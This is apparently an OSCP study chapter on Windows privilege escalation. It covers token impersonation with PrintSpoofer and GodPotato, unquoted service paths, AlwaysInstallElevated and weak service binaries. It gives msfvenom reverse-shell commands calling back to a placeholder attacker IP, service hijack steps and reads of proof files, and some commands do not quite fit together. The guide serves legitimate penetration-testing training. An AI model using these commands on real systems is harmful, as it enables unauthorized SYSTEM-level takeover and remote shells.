# Windows Privilege Escalation Techniques

> **Difficulty:** Intermediate  
> **Prerequisites:** [05 - Windows Host Enumeration](05-windows-enumeration.md)  
> **Estimated Study Time:** 3 hours  
> **OSCP Relevance:** Critical (Required to achieve full SYSTEM compromise on Windows exam machines)

---

## Learning Objectives
- [ ] Master the 10 Windows Privilege Escalation Candidate Classes from `CS.txt`.
- [ ] Exploit unquoted service paths, weak service binary permissions, and weak service configurations.
- [ ] Exploit token impersonation privileges (`SeImpersonatePrivilege` / Potato family).
- [ ] Execute DLL search-order hijacking and AlwaysInstallElevated abuse.
- [ ] Capture the required Windows proof artifacts (`proof.txt`) under `NT AUTHORITY\SYSTEM`.

---

## 1. What Is It?
Windows privilege escalation is the phase of exploitation where a penetration tester elevates privileges from a low-level service account (e.g., `iis apppool`, `LOCAL SERVICE`) or standard local user to **`NT AUTHORITY\SYSTEM`** or the built-in local `Administrator`.

## 2. Why Does It Matter?
Each standalone machine awards 10 points for low-privilege access and 10 points for local privilege escalation. Full points require capturing `proof.txt` from the Administrator desktop using an interactive administrative shell.

## 3. How Does It Work?
### The 10 Windows Privilege Escalation Candidate Classes
```text
1. Weak Service Binary Permissions    (Low-priv user can modify/replace service .exe)
2. Weak Service Configuration        (Low-priv user can alter service binPath via SCM)
3. Unquoted Service Paths             (Spaces in path without quotes; intermediate write access)
4. Writable Scheduled-Task Scripts   (Task runs elevated; script or parent dir writable)
5. Weak Registry Permissions          (Startup run keys, service registry keys writable)
6. Credential Exposure in Files      (Unattend.xml, web.config, scripts, SAM backups)
7. DLL Search-Order Weakness         (Missing DLL in app directory writable by user)
8. PATH Variable Weakness            (Writable directory precedes system path)
9. AlwaysInstallElevated Policy       (HKLM and HKCU registry keys set to 1)
10. Token Privilege Abuse             (SeImpersonatePrivilege / Potato exploits)
```

## 4. Technical Deep Dive
### Validation Questions for Candidate Paths
Before executing an exploit, answer these five validation questions:
1. *Which account executes the candidate component?* (Must execute as `SYSTEM` or `Administrator`).
2. *What exact resource can the current user modify?* (Binary, script, registry key, or directory).
3. *Is the component actually triggered?* (Can the service be restarted, or does a task run periodically?).
4. *Does the modified component execute in the intended context?*
5. *Can success be proved without damaging the lab?*

### Step-by-Step Exploitation Scenarios
#### Scenario 1: Token Impersonation (`SeImpersonatePrivilege`)
If `whoami /priv` shows `SeImpersonatePrivilege`:
```cmd
PrintSpoofer.exe -i -c cmd.exe
# or
GodPotato-NET4.exe -cmd "cmd.exe /c whoami"
```
*Result*: Instant shell running as `NT AUTHORITY\SYSTEM`.

#### Scenario 2: Unquoted Service Path
1. Identify unquoted path:
   `C:\Program Files\Development Tools\Service\daemon.exe`
2. Check write permissions on `C:\Program Files\Development Tools`:
   ```cmd
   icacls "C:\Program Files\Development Tools"
   ```
3. If `(W)` or `(F)` is granted to `Users`, drop payload as `Service.exe`:
   ```cmd
   msfvenom -p windows/x64/shell_reverse_tcp LHOST=[ATTACKER_IP] LPORT=[ATTACKER_PORT] -f exe -o [PAYLOAD-OMITTED].exe
   copy Service.exe "C:\Program Files\Development Tools\Service.exe"
   ```
4. Restart service:
   ```cmd
   sc stop TargetService
   sc start TargetService
   ```

#### Scenario 3: AlwaysInstallElevated
If both registry keys equal `1`:
```cmd
msfvenom -p windows/x64/shell_reverse_tcp LHOST=[ATTACKER_IP] LPORT=[ATTACKER_PORT] -f exe -o [PAYLOAD-OMITTED].exe
msiexec /quiet /qn /i install.msi
```

> ⚠️ This topic requires additional research beyond raw source CS.txt:
> - Detailed DLL Hijacking mechanics using Procmon.
> - `SeBackupPrivilege` exploitation to extract SAM and SYSTEM hives.
> - Bypassing UAC via mock directories and trusted publisher auto-elevation.
> *Recommended Sources*: OffSec PEN-200 Windows PrivEsc, LOLBAS Project, HackTricks Windows PrivEsc.

## 5. Enumeration Perspective
Prioritize configuration weaknesses over kernel exploits. Windows kernel exploits (e.g., RottenPotato, CLFS) can crash the operating system, causing downtime and lost exam time.

## 6. Attack Perspective
Once `SYSTEM` is achieved:
```cmd
whoami                :: NT AUTHORITY\SYSTEM
hostname
ipconfig
type C:\Users\Administrator\Desktop\proof.txt
```
Capture the required proof screenshot immediately.

## 7. Defensive Perspective
Enclose service paths in quotes. Restrict permissions on application folders in `C:\Program Files`. Disable `AlwaysInstallElevated`. Remove unnecessary service privileges.

## 8. Real-World Example
A compromised Windows web application was running as `iis apppool\defaultapppool`. The service had `SeImpersonatePrivilege`. Running `GodPotato` allowed executing a reverse shell that connected back to Kali with `NT AUTHORITY\SYSTEM` privileges in under 5 seconds.

## 9. Practical Lab Exercise
- **Objective**: Escalate privileges via a weak service binary.
- **Procedure**:
  1. Identify a service whose binary is writable by the current user using `icacls`.
  2. Backup the original binary:
     ```cmd
     copy "C:\Path\service.exe" "C:\Path\service.exe.bak"
     ```
  3. Replace the binary with a netcat reverse shell executable.
  4. Restart the service and catch the root shell on your listener.
  5. Restore the original binary after verification.

## 10. Common Mistakes
- Replacing a service binary without backing up the original file, causing service startup failure and target instability.
- Overlooking spaces in unquoted service paths.

## 11. Related Concepts
- [Windows Users, Groups & Tokens](02-users-groups.md)
- [Windows Services & Registry](03-services.md)
- [Windows Privilege Escalation Playbook](../07-privesc/03-windows-privesc.md)
- [Evidence Capture & Proof of Concept](../12-reporting/03-evidence.md)

## 12. OSCP Relevance
### Why does an OSCP student need this?
To earn the 10 privilege escalation points on Windows standalone machines.
### Where does it appear during enumeration?
Following low-privilege initial access on Windows.
### How could it become part of an attack path?
Escalating from `iis apppool` or a standard user to `SYSTEM`.
### Which later OSCP topic depends on it?
Evidence capture, reporting, and lateral movement.

## 13. Key Takeaways
- Review the 10 candidate classes.
- Use Potato exploits if `SeImpersonatePrivilege` is enabled.
- Quote service paths and verify permissions with `icacls`.

## 14. Knowledge Check
1. What five validation questions should be answered before attempting a Windows service escalation?
2. What makes an unquoted service path exploitable by an unprivileged user?

## Sources
- OffSec PEN-200 Windows Privilege Escalation.
- LOLBAS Project (lolbas-project.github.io).
